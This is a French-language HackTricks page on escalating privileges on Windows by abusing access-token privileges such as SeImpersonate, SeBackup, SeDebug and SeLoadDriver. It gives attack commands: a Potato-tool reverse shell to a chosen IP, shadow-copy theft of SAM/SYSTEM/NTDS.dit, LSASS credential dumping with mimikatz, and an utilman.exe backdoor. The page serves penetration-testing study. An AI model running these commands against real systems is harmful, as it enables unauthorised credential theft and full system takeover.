# <span class="translation-source-anchor" id="abusing-tokens"></span>Abus de jetons

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tokens"></span>Jetons

Si vous **ne savez pas ce que sont les jetons d’accès Windows** , lisez cette page avant de continuer :


{{#ref}}
access-tokens.md
{{#endref}}

**Vous pouvez peut-être élever vos privilèges en abusant des jetons que vous détenez déjà.**

### SeImpersonatePrivilege

Ce privilège permet à un processus d’emprunter l’identité d’un jeton (mais pas d’en créer un) lorsqu’il peut obtenir un handle vers ce jeton. Un jeton privilégié peut être obtenu auprès d’un service Windows (DCOM) en l’incitant à effectuer une authentification NTLM auprès d’un exploit, ce qui permet ensuite d’exécuter un processus avec les privilèges SYSTEM.<sup>[[2]](#references)</sup> Cette technique peut être exploitée à l’aide d’outils tels que [JuicyPotato](https://github.com/ohpe/juicy-potato), [RogueWinRM](https://github.com/antonioCoco/RogueWinRM) (qui nécessite que WinRM soit désactivé), [SweetPotato](https://github.com/CCob/SweetPotato) et [PrintSpoofer](https://github.com/itm4n/PrintSpoofer).

Une application Web accessible uniquement via loopback peut constituer une piste distincte de coercition si un utilisateur local peut accéder à un point de terminaison authentifié qui envoie une requête à une URL choisie par l’appelant sous une identité plus privilégiée. Examinez les contrôles d’autorisation et les restrictions d’URL du point de terminaison, l’identité réelle du client sortant et son comportement d’authentification, ainsi que la possibilité pour ce client d’accéder à un écouteur contrôlé par l’utilisateur disposant de privilèges moindres. La présence de `SeImpersonatePrivilege`, d’un écouteur IIS ou d’un paramètre de récupération d’URL ne suffit pas à établir l’existence d’un jeton privilégié ou d’une voie d’élévation de privilèges. Effectuez cette vérification de manière passive ; n’envoyez pas de requêtes de coercition pendant l’énumération. Consultez la documentation de Microsoft sur [l’emprunt d’identité client](https://learn.microsoft.com/en-us/windows/win32/secauthz/client-impersonation) et [l’identité du pool d’applications IIS](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities).

Notes récentes pour les opérateurs :

- **JuicyPotato est obsolète** : sous Windows 10 1809+/Server 2019+, préférez **GodPotato**, **SigmaPotato**, **PrintNotifyPotato**, **RoguePotato**, **SharpEfsPotato/EfsPotato**, ou **PrintSpoofer** , selon la surface RPC/COM encore accessible.
- Si vous avez compromis un service exécuté sous le compte **`LOCAL SERVICE`** ou **`NETWORK SERVICE`** et que `whoami /priv` affiche un **jeton filtré** sans `SeImpersonatePrivilege`/`SeAssignPrimaryTokenPrivilege`, récupérez d’abord l’**ensemble de privilèges par défaut** du compte (par exemple avec **FullPowers**), puis réessayez avec la famille Potato.<sup>[[3]](#references)</sup>
- Certaines versions dérivées plus récentes sont plus pratiques pour les opérateurs que les outils d’origine. Par exemple, **SigmaPotato** ajoute l’exécution par réflexion/en mémoire et la compatibilité avec les versions modernes de Windows, tandis que **PrintNotifyPotato** exploite le service COM PrintNotify et peut s’avérer utile lorsque la voie classique via Spooler est désactivée.

```cmd
FullPowers.exe -c "cmd /c whoami /priv" -z
GodPotato.exe -cmd "cmd /c whoami"
SigmaPotato.exe --revshell <ip> <port>
PrintNotifyPotato.exe whoami
```


{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}


{{#ref}}
juicypotato.md
{{#endref}}

### SeAssignPrimaryPrivilege

Ce privilège est très similaire à **SeImpersonatePrivilege** ; il utilise la **même méthode** pour obtenir un jeton privilégié.\
Ensuite, ce privilège permet **d’attribuer un jeton principal** à un nouveau processus ou à un processus suspendu. Avec le jeton d’emprunt d’identité privilégié, vous pouvez en dériver un jeton principal (DuplicateTokenEx).\
Avec le jeton, vous pouvez créer un **nouveau processus** avec « CreateProcessAsUser » ou créer un processus suspendu et **définir le jeton** (en général, vous ne pouvez pas modifier le jeton principal d’un processus en cours d’exécution).<sup>[[2]](#references)</sup>

### SeTcbPrivilege

Si vous avez activé ce jeton, vous pouvez utiliser **KERB_S4U_LOGON** pour obtenir un **jeton d’emprunt d’identité** pour n’importe quel autre utilisateur sans connaître ses identifiants, **ajouter un groupe arbitraire** (admins) au jeton, définir le **niveau d’intégrité** du jeton sur « **moyen** », et attribuer ce jeton au **thread actuel** (SetThreadToken).<sup>[[2]](#references)</sup>

### SeBackupPrivilege

Ce privilège permet au système d’accorder un **accès en lecture complet** à n’importe quel fichier (limité aux opérations de lecture). Il est utilisé pour **lire les hachages des mots de passe des comptes Administrateur locaux** dans le registre, après quoi des outils comme « **psexec** » ou « **wmiexec** » peuvent être utilisés avec le hachage (technique Pass-the-Hash). Cependant, cette technique échoue dans deux cas : lorsque le compte Administrateur local est désactivé, ou lorsqu’une stratégie supprime les droits d’administration des Administrateurs locaux qui se connectent à distance.<sup>[[2]](#references)</sup>\
En pratique, le flux de travail intégré le plus fiable est généralement **VSS + `robocopy /b`** : créer/exposer une copie fantôme, puis copier `SAM`/`SYSTEM` ou `NTDS.dit` en **mode sauvegarde**, ce qui contourne les ACL des fichiers.<sup>[[4]](#references)</sup>

```cmd
:: shadow.txt
set context persistent nowriters
add volume c: alias tk
create
expose %tk% z:

:: then copy sensitive files from the snapshot
diskshadow /s shadow.txt
robocopy /b z:\Windows\System32\Config C:\temp SAM SYSTEM SECURITY
robocopy /b z:\Windows\NTDS C:\temp ntds.dit
```

Vous pouvez **abuser de ce privilège** avec :

- [https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1](https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1)
- [https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug](https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug)
- en suivant **IppSec** dans [https://www.youtube.com/watch?v=IfCysW0Od8w\&t=2610\&ab_channel=IppSec](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610&ab_channel=IppSec)
- Ou comme expliqué dans la section **Escalade de privilèges avec les opérateurs de sauvegarde** de :


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### SeRestorePrivilege

Ce privilège accorde une **autorisation d’écriture** sur n’importe quel fichier système, indépendamment de sa liste de contrôle d’accès (ACL). Il ouvre de nombreuses possibilités d’escalade, notamment la capacité à **modifier des services**, à effectuer du détournement de DLL et à définir des **débogueurs** via les options d’exécution des fichiers image, entre autres techniques.<sup>[[2]](#references)</sup>

### SeCreateTokenPrivilege

SeCreateTokenPrivilege est une autorisation puissante, particulièrement utile lorsqu’un utilisateur peut emprunter l’identité d’autres jetons, mais aussi en l’absence de SeImpersonatePrivilege. Cette capacité repose sur la possibilité d’emprunter l’identité d’un jeton représentant le même utilisateur et dont le niveau d’intégrité ne dépasse pas celui du processus actuel.<sup>[[2]](#references)</sup>

**Points clés :**

- **Emprunt d’identité sans SeImpersonatePrivilege :** Il est possible d’exploiter SeCreateTokenPrivilege pour une élévation de privilèges en empruntant l’identité de jetons dans certaines conditions.
- **Conditions d’emprunt d’identité d’un jeton :** Pour réussir, le jeton cible doit appartenir au même utilisateur et avoir un niveau d’intégrité inférieur ou égal à celui du processus qui tente l’emprunt d’identité.
- **Création et modification de jetons d’emprunt d’identité :** Les utilisateurs peuvent créer un jeton d’emprunt d’identité et le renforcer en y ajoutant le SID (identificateur de sécurité) d’un groupe privilégié.

### SeLoadDriverPrivilege

Ce privilège permet à un processus de **charger et décharger des pilotes de périphériques** en créant une entrée de registre contenant les valeurs spécifiques `ImagePath` et `Type`. Comme l’accès direct en écriture à `HKLM` (HKEY_LOCAL_MACHINE) est restreint, `HKCU` (HKEY_CURRENT_USER) peut être utilisé à la place. Toutefois, un chemin spécifique est nécessaire pour que le noyau reconnaisse l’entrée `HKCU` comme une configuration de pilote.<sup>[[2]](#references)</sup>

L’utilisation offensive moderne repose généralement sur le **BYOVD** (utilisation de son propre pilote vulnérable) : charger un pilote de noyau **signé mais vulnérable** , puis utiliser ses IOCTL pour désactiver les protections ou obtenir l’exécution de code dans le noyau. Gardez à l’esprit que, sur les versions récentes de Windows 11/Server, la **liste de blocage des pilotes vulnérables de Microsoft** et/ou **HVCI/Intégrité de la mémoire** font souvent échouer les anciennes chaînes d’exploitation publiques. Les exemples classiques de type `szkg64.sys` ne sont donc plus fiables dans tous les cas.

Ce chemin est `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName`, où `<RID>` est l’identifiant relatif (RID) de l’utilisateur actuel. Dans `HKCU`, il faut créer ce chemin complet et définir deux valeurs :<sup>[[2]](#references)</sup>

- `ImagePath`, qui correspond au chemin du binaire à exécuter
- `Type`, avec la valeur `SERVICE_KERNEL_DRIVER` (`0x00000001`).

**Étapes à suivre :**

1. Accédez à `HKCU` au lieu de `HKLM`, car l’accès en écriture est restreint.
2. Créez le chemin `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName` dans `HKCU`, où `<RID>` représente l’identifiant relatif de l’utilisateur actuel.
3. Définissez `ImagePath` sur le chemin d’exécution du binaire.
4. Attribuez à `Type` la valeur `SERVICE_KERNEL_DRIVER` (`0x00000001`).

```python
# Example Python code to set the registry values
import winreg as reg

# Define the path and values
path = r'Software\YourPath\System\CurrentControlSet\Services\DriverName' # Adjust 'YourPath' as needed
key = reg.OpenKey(reg.HKEY_CURRENT_USER, path, 0, reg.KEY_WRITE)
reg.SetValueEx(key, "ImagePath", 0, reg.REG_SZ, "path_to_binary")
reg.SetValueEx(key, "Type", 0, reg.REG_DWORD, 0x00000001)
reg.CloseKey(key)
```

Autres façons d’exploiter ce privilège : [https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege)

### SeTakeOwnershipPrivilege

Ce privilège est similaire à **SeRestorePrivilege**. Sa fonction principale permet à un processus de **prendre possession d’un objet**, sans devoir obtenir explicitement un accès discrétionnaire, grâce aux droits d’accès WRITE_OWNER. La procédure consiste d’abord à prendre possession de la clé de registre visée afin de pouvoir y écrire, puis à modifier la DACL pour autoriser les opérations d’écriture.<sup>[[2]](#references)</sup>

```bash
takeown /f 'C:\some\file.txt' #Now the file is owned by you
icacls 'C:\some\file.txt' /grant <your_username>:F #Now you have full access
# Use this with files that might contain credentials such as
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software
%WINDIR%\repair\security
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
c:\inetpub\wwwwroot\web.config
```

### SeDebugPrivilege

Ce privilège permet de **déboguer d’autres processus**, notamment de lire et d’écrire dans leur mémoire. Il permet de recourir à diverses stratégies d’injection en mémoire capables d’échapper à la plupart des antivirus et des solutions de prévention des intrusions sur l’hôte.<sup>[[2]](#references)</sup>

Sous Windows moderne, gardez à l’esprit que `SeDebugPrivilege` suffit généralement pour ouvrir des **processus SYSTEM non protégés** et dupliquer leurs jetons, mais ne garantit **pas** que vous puissiez accéder à **LSASS**. Si **RunAsPPL / LSA Protection** est activé, les processus non protégés ne peuvent ni lire LSASS ni y injecter du code, même si `SeDebugPrivilege` est présent. Dans ce cas, récupérez le jeton d’un autre processus SYSTEM non-PPL, ou combinez cette méthode avec un contournement de PPL/BYOVD au lieu de supposer que `procdump` fonctionnera. Pour un exemple complet de copie de jeton avec `SeDebugPrivilege` + `SeImpersonatePrivilege`, consultez [cette page](sedebug-+-seimpersonate-copy-token.md).

#### <span class="translation-source-anchor" id="dump-memory"></span>Vider la mémoire

Vous pouvez utiliser [ProcDump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump) de la [suite SysInternals](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite) pour **capturer la mémoire d’un processus**. Plus précisément, cela peut s’appliquer au processus **Local Security Authority Subsystem Service (**[**LSASS**](https://en.wikipedia.org/wiki/Local_Security_Authority_Subsystem_Service)**)** , qui est chargé de stocker les identifiants des utilisateurs une fois qu’ils se sont connectés à un système.

Vous pouvez ensuite charger ce vidage dans mimikatz pour obtenir des mots de passe :

```
mimikatz.exe
mimikatz # log
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
```

Un vidage LSASS lisible, enregistré précédemment, peut être disponible même si le compte actuel n’a pas l’autorisation de capturer le processus protégé en cours d’exécution. Considérez un fichier de vidage ou une archive portant un nom similaire comme une simple piste : vérifiez l’accès et le contenu, puis déterminez si les identifiants récupérés sont toujours valides et confèrent un contexte de privilèges plus élevés. Le nom d’un fichier ne prouve pas à lui seul qu’une archive contient un vidage ni que les identifiants peuvent être réutilisés.

#### <span class="translation-source-anchor" id="rce"></span>Exécution de code à distance (RCE)

Pour obtenir un shell `NT SYSTEM`, vous pouvez utiliser :

- [**Exploitation de SeDebugPrivilege (C++)**](https://github.com/bruno-1337/SeDebugPrivilege-Exploit)
- [**PoC SeDebugPrivilege (C#)**](https://github.com/daem0nc0re/PrivFu/tree/main/PrivilegedOperations/SeDebugPrivilegePoC)
- [**psgetsys.ps1 (script PowerShell)**](https://raw.githubusercontent.com/decoder-it/psgetsystem/master/psgetsys.ps1)

```bash
# Get the PID of a process running as NT SYSTEM
import-module psgetsys.ps1; [MyProcess]::CreateProcessFromParent(<system_pid>,<command_to_execute>)
```

### SeManageVolumePrivilege

Ce droit (Effectuer des tâches de maintenance des volumes) peut permettre des opérations privilégiées sur les volumes, mais ne garantit pas à lui seul l’obtention d’un handle lisible sur un volume brut ni l’accès arbitraire aux fichiers. Les ACL des périphériques, l’état du jeton, la version de Windows et l’opération demandée restent déterminants. Une opération de contrôle de volume autorisée peut plutôt modifier les ACL du système de fichiers ; il s’agit d’une action modificatrice susceptible d’affecter l’ensemble du volume. Sur un hôte CA, l’exploitation des certificats nécessite également l’accès à du matériel de clé privée utilisable, et les fichiers protégés par EFS nécessitent toujours une clé de déchiffrement ou de récupération autorisée. Consultez les prérequis détaillés ci-dessous.<sup>[[5]](#references)</sup>

Consultez les techniques détaillées et les mesures d’atténuation :

{{#ref}}
semanagevolume-perform-volume-maintenance-tasks.md
{{#endref}}

## <span class="translation-source-anchor" id="check-privileges"></span>Vérifier les privilèges

```
whoami /priv
```

Les **jetons qui apparaissent comme désactivés** peuvent généralement être activés ; vous pouvez donc souvent exploiter les privilèges _activés_ comme _désactivés_ .

### <span class="translation-source-anchor" id="enable-all-the-tokens"></span>Activer tous les jetons

Si certains privilèges sont désactivés, vous pouvez utiliser le script [**EnableAllTokenPrivs.ps1**](https://raw.githubusercontent.com/fashionproof/EnableAllTokenPrivs/master/EnableAllTokenPrivs.ps1) pour activer tous les jetons :

```bash
.\EnableAllTokenPrivs.ps1
whoami /priv
```

Ou le **script** intégré à cet [**article**](https://www.leeholmes.com/adjusting-token-privileges-in-powershell/).

## <span class="translation-source-anchor" id="table"></span>Tableau

Aide-mémoire complet des privilèges de jeton sur [https://github.com/gtworek/Priv2Admin](https://github.com/gtworek/Priv2Admin) ; le résumé ci-dessous ne présente que les moyens directs d’exploiter le privilège pour obtenir une session administrateur ou lire des fichiers sensibles.<sup>[[1]](#references)</sup>

| Privilège                  | Impact      | Outil                    | Voie d’exécution                                                                                                                                                                                                                                                                                                                                     | Remarques                                                                                                                                                                                                                                                                                                                        |
| -------------------------- | ----------- | ----------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| **`SeAssignPrimaryToken`** | _**Administrateur**_ | Outil tiers          | _« Cela permettrait à un utilisateur d’usurper des jetons et d’élever ses privilèges jusqu’au niveau NT SYSTEM à l’aide d’outils comme potato.exe, rottenpotato.exe et juicypotato.exe »_                                                                                                                                                                                                      | Merci à [Aurélien Chalot](https://twitter.com/Defte_) pour la mise à jour. J’essaierai bientôt de reformuler cela sous la forme d’une procédure plus pratique.                                                                                                                                                                                         |
| **`SeBackup`**             | **Menace**  | _**Commandes intégrées**_ | Lire des fichiers sensibles avec `robocopy /b` ou des outils de copie dédiés prenant en charge SeBackup.                                                                                                                                                                                                                                                                 | <p>- Idéal pour `SAM`/`SYSTEM`, `SECURITY`, `NTDS.dit` et parfois `%WINDIR%\MEMORY.DMP`.<br><br>- `robocopy` est pratique, mais les cmdlets et API SeBackup dédiés offrent souvent plus de souplesse pour les fichiers ouverts ou verrouillés.</p>                                                                                                   |
| **`SeCreateToken`**        | _**Administrateur**_ | Outil tiers          | Créer un jeton arbitraire, y compris avec des droits d’administrateur local, à l’aide de `NtCreateToken`.                                                                                                                                                                                                                                                                          |                                                                                                                                                                                                                                                                                                                                |
| **`SeDebug`**              | _**Administrateur**_ | **PowerShell**          | Dupliquer un jeton SYSTEM **non-PPL** ou vider la mémoire d’un processus non protégé.                                                                                                                                                                                                                                                                 | <p>L’extraction de LSASS est généralement bloquée si RunAsPPL/LSA Protection est activé.</p><p>Script disponible sur [FuzzySecurity](https://github.com/FuzzySecurity/PowerShell-Suite/blob/master/Conjure-LSASS.ps1)</p>                                                                                                               |
| **`SeImpersonate`**        | _**Administrateur**_ | Outil tiers          | Utiliser la **famille Potato** / l’usurpation via canal nommé pour lancer un processus SYSTEM (`PrintSpoofer`, `RoguePotato`, `GodPotato`, `SigmaPotato`, `PrintNotifyPotato`, etc.).                                                                                                                                                                                    | <p>Particulièrement utile avec des comptes de service tels que IIS APPPOOL, MSSQL, des tâches planifiées, ou tout contexte disposant déjà de `SeImpersonatePrivilege`.</p>                                                                                                                                                                            |
| **`SeLoadDriver`**         | _**Administrateur**_ | Outil tiers          | <p>1. Charger un pilote de noyau signé mais vulnérable (BYOVD)<br>2. Utiliser les IOCTL du pilote pour obtenir un accès R/W au noyau, désactiver les outils de sécurité ou obtenir les privilèges SYSTEM<br><br>Autre possibilité : utiliser le privilège pour décharger des pilotes liés à la sécurité avec la commande intégrée <code>fltMC</code>, par exemple <code>fltMC sysmondrv</code></p>                     | <p>Les anciens pilotes publics tels que <code>szkg64.sys</code> sont de plus en plus bloqués sur les versions modernes de Windows par la liste de blocage des pilotes vulnérables / HVCI.</p>                                                                                                                                                                               |
| **`SeRestore`**            | _**Administrateur**_ | **PowerShell**          | <p>1. Lancer PowerShell/ISE avec le privilège SeRestore présent.<br>2. Activer le privilège avec <a href="https://github.com/gtworek/PSBits/blob/master/Misc/EnableSeRestorePrivilege.ps1">Enable-SeRestorePrivilege</a>).<br>3. Renommer utilman.exe en utilman.old<br>4. Renommer cmd.exe en utilman.exe<br>5. Verrouiller la console et appuyer sur Win+U</p> | <p>Certains logiciels antivirus peuvent détecter l’attaque.</p><p>Une autre méthode consiste à remplacer les exécutables de service stockés dans « Program Files » en utilisant le même privilège</p>                                                                                                                                                            |
| **`SeTakeOwnership`**      | _**Administrateur**_ | _**Commandes intégrées**_ | <p>1. <code>takeown.exe /f "%windir%\system32"</code><br>2. <code>icacls.exe "%windir%\system32" /grant "%username%":F</code><br>3. Renommer cmd.exe en utilman.exe<br>4. Verrouiller la console et appuyer sur Win+U</p>                                                                                                                                       | <p>Certains logiciels antivirus peuvent détecter l’attaque.</p><p>Une autre méthode consiste à remplacer les exécutables de service stockés dans « Program Files » en utilisant le même privilège.</p>                                                                                                                                                           |
| **`SeTcb`**                | _**Administrateur**_ | Outil tiers          | <p>Manipuler les jetons pour inclure des droits d’administrateur local. SeImpersonate peut être nécessaire.</p><p>À vérifier.</p>                                                                                                                                                                                                                                     |                                                                                                                                                                                                                                                                                                                                |

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [gtworek/Priv2Admin - chemins d’exploitation des privilèges Windows vers l’administration](https://github.com/gtworek/Priv2Admin)
- [2] [Abus des privilèges de jeton pour l’élévation de privilèges locale (LPE)](https://github.com/hatRiot/token-priv/blob/master/abusing_token_eop_1.0.txt)
- [3] [itm4n – Rendez-moi mes privilèges! s’il vous plaît ?](https://itm4n.github.io/localservice-privileges/)
- [4] [Microsoft – Robocopy (`/b` le mode sauvegarde contourne les contrôles des ACL de fichiers/dossiers)](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [5] [Microsoft – Effectuer des tâches de maintenance de volumes (SeManageVolumePrivilege)](https://learn.microsoft.com/previous-versions/windows/it-pro/windows-10/security/threat-protection/security-policy-settings/perform-volume-maintenance-tasks)
- [6] [0xdf – HTB : Certificate (SeManageVolumePrivilege → exfiltration de la clé de l’AC → certificat doré)](https://0xdf.gitlab.io/2025/10/04/htb-certificate.html)

{{#include ../../banners/hacktricks-training.md}}
